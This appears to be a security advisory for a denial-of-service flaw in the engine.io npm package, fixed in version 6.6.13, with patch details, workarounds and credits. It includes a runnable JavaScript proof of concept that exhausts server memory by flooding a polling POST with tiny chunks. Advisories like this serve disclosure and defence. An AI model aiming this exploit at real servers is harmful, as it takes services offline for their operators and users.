---
id: "ghsa-c8pq-854x-25q2"
title: "GHSA-c8pq-854x-25q2: Socket.IO: Engine.IO DoS via memory exhaustion"
aliases:
  - "GHSA-c8pq-854x-25q2"
  - "CVE-2026-144306"
order: 79738795
ghsa:
  id: "GHSA-c8pq-854x-25q2"
  severity: "HIGH"
  published: "2026-12-04T21:53:24Z"
  modified: "2026-12-04T21:53:24Z"
  ecosystems:
    - "npm"
  packages:
    - "engine.io"
  cwes:
    - "CWE-770"
---

# GHSA-c8pq-854x-25q2: Socket.IO: Engine.IO DoS via memory exhaustion

| Field | Value |
| --- | --- |
| Advisory | GHSA-c8pq-854x-25q2 |
| Aliases | CVE-2026-144306 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-770](https://cwe.mitre.org/data/definitions/770.html) |
| Published | 2026-12-04T21:53:24Z |
| Modified | 2026-12-04T21:53:24Z |
| Reviewed by GitHub | 2026-12-04T21:53:24Z |
| Published by NVD | 2026-12-03T18:17:27Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | engine.io | introduced 0, fixed 6.6.13 |  |

## Details

##### Summary

A Denial-of-Service (DoS) vulnerability exists in Engine.IO server due to **unbounded chunk buffering** when processing polling POST requests.

**This vulnerability primarily affects direct connections to the Engine.IO server** (without a reverse proxy), as most reverse proxies (Nginx, HAProxy, Apache) will concatenate chunks before forwarding them to the backend. An attacker with direct access could send a request body split into many small chunks, forcing the server to create excessive string objects and causing memory exhaustion.

##### Proof of concept

```js
import http from "node:http";
import { Server } from "engine.io";
import { Socket } from "engine.io-client";

// Start a vulnerable Engine.IO server
const engine = new Server();
const server = http.createServer();
engine.attach(server);

server.listen(3000, async () => {
  console.log("Vulnerable server listening on port 3000");

  // Create a connection first to get a session ID
  const client = new Socket("ws://localhost:3000", { transports: ["polling"] });
  await new Promise((resolve) => client.on("open", resolve));

  // Attacker: Send polling POST with many small chunks (exceeds safe buffer limit)
  const nodeReq = http.request(
    {
      hostname: "localhost",
      port: 3000,
      path: `/engine.io/?transport=polling&EIO=4&sid=${client.id}`,
      method: "POST",
      headers: {
        "Content-Type": "text/plain",
        "Transfer-Encoding": "chunked",
      },
    },
    (res) => {
      console.log("Response status:", res.statusCode);
      client.close();
      server.close();
    }
  );

  // Send many small chunks to exhaust memory
  for (let i = 0; i < 50_000; i++) {
    nodeReq.write("a");
  }
  nodeReq.end();
});
```

**Expected Result:** The server may run out of memory or experience severe performance degradation due to excessive string concatenation and chunk buffering.

##### Patches

Fixed in:

- `engine.io@6.6.13` (via commit https://github.com/socketio/socket.io/commit/f0df289212e6ff138723933e33db891796f4d3d1)

##### Workarounds

In vulnerable versions, the issue can be mitigated by:

1. **Using a reverse proxy** (e.g., Nginx, HAProxy, Apache) - Most reverse proxies concatenate chunks before forwarding, effectively neutralizing this attack vector
2. **Limiting request body size at the reverse proxy level** (e.g., Nginx `client_max_body_size`)
3. **Rate limiting connections per IP** to prevent chunk flooding
4. **Disabling polling transport** if your application only needs WebSocket:
 
```js
const engine = new Server({
  transports: ["websocket"]
});
```

Note: These are **temporary mitigations**. Upgrading to `engine.io@6.6.13` and above is the recommended fix.

##### Credits

The vulnerability was responsibly disclosed by [Salih Çağlar İspirli](https://github.com/hicay).

## References

- WEB: <https://github.com/socketio/socket.io/security/advisories/GHSA-c8pq-854x-25q2>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-144306>
- WEB: <https://github.com/socketio/socket.io/commit/f0df289212e6ff138723933e33db891796f4d3d1>
- PACKAGE: <https://github.com/socketio/socket.io>
- WEB: <https://github.com/socketio/socket.io/releases/tag/engine.io@6.6.13>
